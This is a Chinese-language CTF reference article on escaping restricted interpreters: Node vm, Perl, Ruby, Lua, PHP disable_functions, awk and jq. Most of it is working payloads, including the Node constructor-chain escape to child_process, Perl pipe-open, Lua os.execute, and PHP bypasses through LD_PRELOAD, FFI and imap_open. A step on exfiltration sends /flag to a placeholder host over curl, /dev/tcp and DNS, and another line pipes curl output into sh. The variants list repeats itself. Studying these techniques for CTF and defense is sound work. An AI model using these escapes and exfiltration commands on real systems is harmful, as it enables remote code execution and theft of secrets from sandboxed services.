---
title: CTF Misc - 多语言沙箱逃逸
categories: ["misc"]
topics:
  - sandbox escape
  - Node.js jail
  - Perl jail
  - Ruby jail
  - Lua jail
  - PHP disable_functions
  - awk
  - jq
signals:
  - jail
  - sandbox
  - nodejs
  - perl
  - ruby
  - lua
  - disable_functions
  - awk
  - jq
load_when: 题目只允许在受限解释器/表达式里执行代码（Node vm、Perl/Ruby/Lua/awk/jq 过滤、PHP disable_functions），需要绕过限制读文件/执行命令。
---

# CTF Misc - 多语言沙箱逃逸

> **适用版本**: Node 20/22、Perl 5.38、Ruby 3.3、Lua 5.4、PHP 8.3、gawk 5.3、jq 1.7（2026）
> **最后更新**: 2026-12-14
> **覆盖**: Node vm 逃逸、Perl open/readpipe、Ruby ObjectSpace、Lua loadstring、PHP disable_functions 绕过、awk system、jq env 读取
> **参考**: PayloadsAllTheThings、Node vm 文档、perlsec、Lua 手册、jq 手册
> **边界**: 容器与 seccomp 层面的逃逸见 `knowledge/pyjails.md`、`knowledge/bashjails.md` 与 `knowledge/misc-node-sandbox.md`；Web 侧模板注入见 `knowledge/web-node-python-rce.md`

---

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

这类题给一个“只能输入表达式/短代码”的入口（`eval`、`vm.runInNewContext`、`jq` 过滤器、`awk` 程序），目标是读出 flag。先找“**能触达外部对象的路径**”。

五分钟内做完：

1. 确认解释器/版本/禁用函数。
2. 找可用的危险原语：`require`、`process`、`File`、`io`、反引号、`system`。
3. 找 filter 的黑名单与正则。
4. 找字符串拼接/编码绕过。
5. 先尝试读文件（比命令执行容易）。

| 现象 | 推断 | 下一步 |
|---|---|---|
| `vm.runInNewContext` | Node 沙箱 | 原型链/构造函数逃逸 |
| 禁用 `system`/`exec` | PHP | 列目录找替代函数 |
| 只让写 `jq` 表达式 | jq | `input_filename`/`env` |
| awk 一行 | awk | `system()`/`getline` |
| 过滤关键字 | WAF | 编码/拼接/无字母 |

## 核心知识点

### 沙箱逃逸通用思路

1. **从对象图找 host 对象**：`this.constructor.constructor('return process')()`。
2. **原型链/修改内建**：污染 `Object.prototype` 让宿主代码执行。
3. **错误对象栈**：`Error.prepareStackTrace` 拿 `caller`。
4. **反射/代理**：`Proxy` 拦截 get 触发。
5. **模块加载**：`require`/`import` 动态。
6. **编码绕过**：`String.fromCharCode`、模板、unicode。

### Node.js 沙箱

`vm` 不是安全边界。常见逃逸：

```js
this.constructor.constructor('return process')().mainModule.require('child_process').execSync('id')
```

变体：

- `process` 拿不到时用 `global.process`；
- `require` 被删 → `module.constructor._load`；
- `Buffer`/`process.binding`；
- `arguments.callee.caller`；
- `Error.prepareStackTrace` + `getThis`。

`isolated-vm` 才是真隔离；`vm2` 有 CVE（原型污染逃逸）。

### Perl 受限环境

常用原语：

```perl
`id`                 # 反引号
system("id");
open(my $fh, "<", "/flag");
print <$fh>;
```

过滤严格时：

- `open` 两参数模式注入（`open(FH, $x)`，`$x` 以 `|` 开头执行）；
- `readpipe`；
- `eval` 字符串；
- `%ENV`；
- `glob`。

### Ruby 与符号

```ruby
`id`
system("id")
IO.read("/flag")
File.open("/flag").read
```

`eval`/`instance_eval`；`send`/`public_send` 调私有方法；`Kernel#open` 管道注入。

### Lua 沙箱

`os.execute`、`io.open`、`loadstring`：

```lua
os.execute("id")
print(io.open("/flag"):read("*a"))
loadstring("os.execute('id')")()
```

沙箱常删 `os`/`io`，但可通过 `debug` 库、`package.loadlib`、`getfenv` 拿回。

### PHP disable_functions

`disable_functions` 只禁函数名，不禁扩展/绕过：

- **LD_PRELOAD**：`putenv` + `mail()`/`error_log` 触发；
- **`pcntl_exec`**（若未禁）；
- **`ImageMagick`/`ffi`**；
- **`imap_open`**（老）；
- **`chdir`+`ini_set`** 改 `open_basedir`；
- **`glob`/`scandir`/`file_get_contents`** 读文件；
- **`proc_open` 替代**：`popen`、`shell_exec` 常一起禁。

```php
print_r(scandir('/'));
echo file_get_contents('/flag');
```

### awk 与 jq

awk：

```awk
BEGIN { system("id") }
BEGIN { while ((getline line < "/flag") > 0) print line }
```

jq：

```jq
$ENV
input_filename
"\(now)"
```

jq 能读 `env`/文件（`--rawfile`），不能直接执行命令，但可配合 `-f`/`input` 泄露。

### 绕过过滤的通法

- 大小写/编码：`\x73ystem`、`${IFS}`；
- 拼接：`"sys"+"tem"`；
- 动态属性：`obj["sys"+"tem"]`；
- 注释/换行；
- Unicode 同形；
- 无字母 payload（bash `$'\x..'`）。

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 规范/算法层（语言语义本身是否还给出逃逸原语）｜L2 实现/库层（Node vm、PHP disable_functions、Perl/Ruby/Lua 解释器的具体版本行为）｜L3 工具/环境层（发行版默认解释器、禁用列表、CSP、离线依赖）｜L4 题型/出题层（CTF 里还考不考纯关键字过滤）；越靠 L1 失效越慢，越靠 L3 越容易被一次镜像升级整体带走。
- **L1｜ECMAScript 的原型链可达性**：仍然成立。`[]["filter"]["constructor"]` 取到 `Function`、再 `Function("return process")()` 拿到宿主对象，这是 ES2023/ES2024 的构造器与类型转换语义，不是 V8 的缺陷，换 SpiderMonkey 或 JSC 一样成立；真正决定成败的是宿主有没有把 `process` 放进上下文，而不是引擎版本。
- **L2｜Node.js 的 `node:vm` 作为隔离边界**：已失效。Node 20 起官方文档仍明写 `vm` 不是安全机制，默认上下文里 `this.constructor.constructor("return process")()` 在 Node 22/24 上照样打通；真隔离要么给 `vm.createContext` 传 `codeGeneration: {strings: false}` 关掉 `eval`/`Function`，要么换 `isolated-vm` 或子进程，`vm2` 已于 2023-07 停止维护。
- **L2｜PHP 8.3/8.4 的 `disable_functions`**：条件可用。它只按函数名禁用，`putenv` 配合 `mail()` 触发的 LD_PRELOAD、未被禁的 `pcntl_exec`、`FFI` 都还在名单之外；但 8.0 起 `assert` 不再对字符串求值、`create_function` 已移除，8.4（2024-11）也没改这套机制，所以本文"列目录找替代函数"的流程仍有效，只是老 payload 要先改写。
- **L2｜Perl 5.38/5.40 的两参数 `open`**：条件可用。`open(FH, $x)` 在 `$x` 以管道符开头时仍会执行命令，perlsec 到今天也没改这条语义；但现代代码多用三参数 `open` 加词法文件句柄，题目若给的是 `use strict` 之后的片段，这条面直接不存在，得回到反引号与 `readpipe`。
- **L2｜Ruby 3.3/3.4 的 `Kernel#open` 管道**：窗口收窄。Ruby 3.0 起 open-uri 不再给 `Kernel#open` 打补丁，`open("http://...")` 这类 SSRF 式写法失效、必须显式 `URI.open`；但 `open("|id")` 的管道语义在 3.3/3.4 上仍然成立，`IO.read` 与 `File.open` 的读文件路径也没变。
- **L3｜Lua 5.4 的删全局式沙箱**：窗口收窄。`os=nil; io=nil` 只清当前环境表，`debug.getregistry()._LOADED` 在 5.4.7（2024-06）上仍能取回被删的库；反过来，宿主一旦用 `luaL_newstate` 建独立 state 只注册白名单，本文所有 gadget 立刻归零，判据就是还有没有 `debug`。
- **L3｜gawk 5.3 与发行版默认 awk**：条件可用。`system("id")` 与 `getline line < "/flag"` 在 gawk 5.3（2023）里都还在，但 Ubuntu 与 Debian 的默认 `awk` 可能指向 mawk，两者重定向语法一致而 `system()` 的实现细节不同，先 `awk --version` 判实现再选 payload，别把 gawk 的写法直接搬过去。
- **L3｜jq 1.7 的读文件能力**：仍然成立。`input_filename`、`$ENV`、`--rawfile` 在 1.7（2023-09）与 1.7.1（2023-12）上都可用，jq 至今没有 `system()`，所以 jq 题的天花板仍是读环境变量与读文件；1.7.1 只修了栈溢出一类问题、没新增执行原语，别指望升级版本带来 RCE。
- **L4｜出题形态迁移**：仍然成立但重心变化。2023 年后多语言 jail 题从"给一段过滤源码找绕过"转向"给一个 WASM 或 QuickJS 子集解释器再加资源上限"，纯 PHP 禁用函数题变少却没消失；判据是入口给的是 `vm.runInNewContext` 还是 `wasmtime`/`quickjs`，后者要按解释器自身的 FFI 面找口子。
- **验证**：`node -p 'process.version + " " + require("vm").runInNewContext("typeof process")'` 输出 `undefined` 才说明本文的 `vm` 逃逸今天仍然成立、输出 `object` 就说明该镜像已关掉代码生成；再依次跑 `php -i | grep disable_functions`、`perl -e 'print $^V'`、`ruby -v`、`jq --version`、`awk --version`，五个解释器版本齐了再决定走哪条原语。

## 攻击链与解题流程

### Step 1：识别解释器与限制面

**前置条件**：题目只给一个输入框/表达式求值入口，或一段「只允许某语言」的受限脚本。

**命令**：

```bash
node -e 'console.log(process.version, typeof require)' 2>&1
php -r 'echo PHP_VERSION, " ", ini_get("disable_functions"), "\n";'
perl -e 'print $^V, " ", join(",", grep { /open|system/ } keys %INC), "\n"'
ruby -e 'p RUBY_VERSION, respond_to?(:system)'
lua -e 'print(_VERSION)'
jq -n 'env | keys'
```

先分清「语言级沙箱」与「进程级沙箱」：`vm.runInNewContext`、Perl `-T`、Ruby `$SAFE`（已废弃）、Lua 删掉 `os/io`、PHP `disable_functions` 都是语言级，逃逸后仍在本进程；seccomp/容器是没有 `os.execute` 的根因，要靠文件系统与内核面。饿汉式排查顺序：版本（决定已知 CVE 与语法）→ 被禁函数/被删全局 → 过滤器正则会拦哪些字符 → 回显通道（stdout、错误页、外带）。

**预期输出**：语言与版本、禁用清单、可用全局、过滤规则、有无回显。

**失败分支**：① 版本号被隐藏 → 用语法特性试探（Lua 5.4 的 `<const>`、PHP 8 的 `match`）；② 回显被吞 → 转布尔/时间盲注；③ 输入被强转成数字 → 走格式化字符串或数组注入路径。

### Step 2：先拿文件读取，再谈命令执行

**前置条件**：确认有读文件能力比命令执行更容易成功。

**命令**：

```php
<?php echo file_get_contents('/flag'); echo implode("\n", scandir('/')); ?>
```

```perl
open(my $fh, '<', '/flag') or die $!; print <$fh>;
```

```ruby
puts File.read('/flag'); p Dir.glob('/f*')
```

```lua
print(io.open('/flag'):read('*a'))
```

```sh
awk 'BEGIN{while((getline l < "/flag")>0) print l}'
jq -n '$ENV | keys'
```

关键点：读文件函数往往没被禁。PHP 的 `file_get_contents`/`glob`/`scandir`/`SplFileObject`，Ruby 的 `File.read`/`Dir.glob`/`IO.readlines`，Perl 的 `open`/`readpipe`，Lua 的 `io.open`/`io.lines`，awk 的 `getline < file`，jq 的 `env`/`$ENV`（只能读环境变量，不能读任意文件）——按这个顺序试，禁得最少的是最朴素的。若 `open` 被禁但 `sysopen`/`readpipe` 在，Perl 仍能读；若 `io` 被删，Lua 走 `debug.getregistry()` 找回 `io` 的 C 闭包。

**预期输出**：flag 或目录列表；至少确认「能读 /etc/passwd」这条基线。

**失败分支**：① `open` 被 taint 模式限制 → 只能开显式白名单，转命令执行面；② 文件路径被正则限制 → 用 `glob`/`*/../flag`/`/proc/self/cwd` 绕；③ 读到了但内容是空 → 文件被 open 后 unlink，走 `/proc/<pid>/fd`。

### Step 3：命令执行的各语言入口

**前置条件**：文件读取失败，或需要执行 `cat`/`ls` 之外的动作。

**命令**：

```js
// Node vm / vm2：从任意对象摸回 Function 构造器
const p = this.constructor.constructor('return process')();
p.mainModule.require('child_process').execSync('cat /flag').toString()
// 等价写法：({}).constructor.constructor('return process')()
```

```perl
open(my $p, '|-', 'cat /flag'); print $p "";
my $out = readpipe('cat /flag'); print $out;
system('cat /flag');
```

```ruby
puts `cat /flag`; system('cat /flag'); puts IO.popen('cat /flag', &:read)
```

```lua
os.execute('cat /flag'); print(io.popen('cat /flag'):read('*a'))
```

```php
<?php system('cat /flag'); echo shell_exec('cat /flag'); echo `cat /flag`; ?>
```

```awk
BEGIN { system("cat /flag") }
```

Node 的 `vm` 不是安全边界：只要拿得到宿主 `Function`，`('return process')()` 就能回到主上下文，再由 `process.mainModule.require`（Node 20 仍需 `createRequire`）取 `child_process`；vm2 在 2023 年后被多次 CVE 打穿，思路都是原型链/异常对象泄露。Perl 的 `open` 第二参以 `|` 开头就是管道，`readpipe` 是反引号的函数形式。PHP 的三个反引号与 `system` 家族只要有任一未被禁即可。

**预期输出**：命令回显，或至少一个可观测副作用（写文件、DNS 查询）。

**失败分支**：① 所有执行函数禁用 → 走 Step 4 的 disable_functions 绕过；② 无回显 → 写文件到 web 目录或走 DNS 外带；③ 命令被白名单拦 → 用 `$IFS`、引号拼接、`/bin/c?t` 通配。

### Step 4：过滤器与 disable_functions 绕过

**前置条件**：存在关键字过滤、长度限制，或 PHP 禁了全部执行函数。

**命令**：

```bash
# 关键字/空格过滤：变量拼接、通配、编码
cat$IFS/flag; /bin/c?t /flag; $'c\x61t' /flag
# PHP disable_functions：LD_PRELOAD + 会 fork 的函数（需 sendmail 或 error_log）
putenv('LD_PRELOAD=/tmp/evil.so'); mail('a@b.c','s','m');
# 其他家族：imap_open（ext-imap）、FFI（PHP>=7.4）、pcntl_exec、Shellshock 经 mail
```

PHP 的 `disable_functions` 只禁用「按名调用的函数」，不阻止「已被扩展注册的间接调用」：`putenv` + `LD_PRELOAD` 要有一个会 `fork/exec` 的触发点（`mail()` 走 `sendmail_path`、`error_log` 走 syslog、`imap_open` 走 c-client），恶意 `.so` 在 `getuid`/`__libc_start_main` 处劫持即可执行命令；`FFI` 在 7.4+ 可绕过一切函数禁用（`FFI::cdef` + `system`）；`imap_open` 的 `-oProxyCommand` 在装了 ext-imap 时直接 RCE。Node 侧靠原型链与 `import('node:child_process')`（动态 import 不受 `require` 被删影响）。

**预期输出**：绕过成功后的命令输出，或写出的 webshell/标记文件。

**失败分支**：① 没有触发 fork 的函数 → 换 `imap_open`/`FFI`；② 无写权限放 `.so` → 写 `/tmp`；③ 版本太新（PHP 8.4 收紧）→ 退回到读文件与 `scandir` 拿 flag。

### Step 5：外带与验证

**前置条件**：命令能跑但没有直接回显。

**命令**：

```bash
cat /flag | base64 | curl -s -X POST --data-binary @- http://your.host/x
cat /flag > /dev/tcp/your.host/9001
nslookup $(cat /flag | base64 | tr -d '=').your.host
```

外带三通道按可用性排序：HTTP（`curl`/`wget`/PHP `file_get_contents('http://…')`）→ DNS（`nslookup`/`dig`/`getent hosts`，注意长度限制，flag 短可整段带出）→ 时间盲注（`sleep` + 条件判断）。验证要同时看三件事：读到的内容是 flag 格式、命令退出码为 0、没有留下会破坏后续步骤的副作用（删文件、改权限）。最后用 `cat /etc/passwd` 这条基线复测，确认不是单次巧合。

**预期输出**：外带服务器收到的 flag；或本地文件里写出的 flag。

**失败分支**：① DNS 出网被禁 → 用 HTTP 到题目同网段；② 出网全禁 → 写进 web 可访问目录再下载；③ 回显被转义 → base64/hex 编码后再带。

## 常见变体与绕过


- **无字母数字**：`$'\x63\x61\x74'`。
- **长度限制**：分步写文件再执行。
- **只回显布尔**：盲注/时间。
- **Node vm2**：原型污染 CVE。
- **Perl taint**：`-T` 下仍可 `open`。
- **Lua sandbox**：`debug.getregistry`。
- **无字母数字**：`$'\x63\x61\x74'`、`$_` 变量拼接、`printf` 构造命令名。
- **长度限制**：分步写脚本再执行，或 `curl host|sh` 单行拉取。
- **只回显布尔**：把读文件结果与猜测比较，逐字符二分。
- **Node vm2 CVE**：2023 年后多条原型链/异常对象逃逸，先打版本再打链。
- **Perl taint（-T）**：仍可 `open` 已白名单路径，或 `readpipe` 走子进程。
- **Lua sandbox**：`debug.getregistry()` 捞回 `io`/`os` 的 C 闭包。

## 工具与脚本模板

- **node / deno**：本地复现 vm 逃逸。
- **php -r**：验证 disable_functions 与 putenv 组合。
- **perl -e**：open 管道与 readpipe 快速验证。
- **ruby -e**：反引号与 ObjectSpace 探测。
- **lua5.4**：沙箱环境复现。
- **gawk**：system/getline 双路径验证。
- **jq**：env/$ENV 读取面确认。
- **xxd/base64**：编码绕过与载荷生成。
- **nc / curl**：外带通道测试。
- **gcc**：编译 LD_PRELOAD 用 `.so`。
- **frida**：进程内 hook 解释器函数。
- **Python 脚本**：批量试 payload 与过滤规则。
```js
// Node vm 逃逸
this.constructor.constructor('return process')().mainModule.require('child_process').execSync('cat /flag').toString()
```

```perl
# Perl 读文件
open(F, "<", "/flag"); print <F>;
# 管道注入
open(F, "|id"); close F;
```

```ruby
# Ruby
puts `cat /flag`
puts File.read("/flag")
```

```lua
-- Lua
print(io.open("/flag"):read("*a"))
os.execute("cat /flag")
```

```php
<?php
echo file_get_contents('/flag');
print_r(scandir('/'));
?>
```

```awk
BEGIN { system("cat /flag") }
```

## 易错点与验证

| 现象 | 原因 | 处理 |
|---|---|---|
| `require` 未定义 | 沙箱删了 | 用 `module.constructor._load` |
| `process` 拿不到 | 上下文隔离 | 原型链/构造器 |
| PHP 函数禁用 | disable_functions | 换函数/LD_PRELOAD |
| Lua 无 io | 沙箱 | `debug`/`package` |
| 过滤大小写 | 正则 | 编码/拼接 |
| 无回显 | 盲 | 外带/DNS |
| 把 vm 当安全边界 | 构造器可回到宿主 | 一律假设可逃逸，按进程内提权处理 |
| 只禁执行函数 | disable_functions 可绕过 | 同时禁 putenv/FFI/imap_open 等间接面 |
| 忘看 taint 模式 | `-T` 下路径受限 | 先读白名单，再找管道 |

验证：读 `/etc/passwd`；命令输出编码正确；flag 格式符合。

## 进阶方向

- V8 沙箱与 `isolated-vm` 边界。
- PHP FFI/扩展绕过。
- 无字母 RCE 生成器。
- 解释器侧信道（时间/错误）。
- 自定义 DSL 沙箱审计。

## 参考来源

- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings) — 访问于 2026-12-14
- [Node vm 文档](https://nodejs.org/api/vm.html) — 访问于 2026-12-14
- [perlsec](https://perldoc.perl.org/perlsec) — 访问于 2026-12-14
- [Perl open](https://perldoc.perl.org/functions/open) — 访问于 2026-12-14
- [Lua 5.4 手册](https://www.lua.org/manual/5.4/) — 访问于 2026-12-14
- [PHP disable_functions](https://www.php.net/manual/en/ini.core.php#ini.disable-functions) — 访问于 2026-12-14
- [jq 手册](https://jqlang.github.io/jq/manual/) — 访问于 2026-12-14
- [GNU awk 手册](https://www.gnu.org/software/gawk/manual/) — 访问于 2026-12-14
- [Ruby ObjectSpace](https://docs.ruby-lang.org/en/master/ObjectSpace.html) — 访问于 2026-12-14
- [ctf-wiki Web](https://ctf-wiki.org/web/introduction/) — 访问于 2026-12-14
